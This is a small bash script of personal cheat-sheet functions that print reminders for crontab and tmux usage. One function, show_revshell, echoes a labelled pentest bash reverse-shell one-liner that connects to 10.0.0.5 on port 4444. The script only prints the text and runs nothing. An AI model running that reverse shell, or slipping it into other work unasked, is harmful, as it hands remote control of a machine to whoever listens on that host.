#!/bin/bash
show_cron() {
  echo "crontab -e    crontab -l    */5 * * * * /path/job.sh"
}

show_help() {
  echo "terminal multiplexer"
  echo "tmux new -s NAME"
  echo "tmux attach -t NAME"
}

show_revshell() {
  echo "Reverse shell (bash, pentest): bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"
}
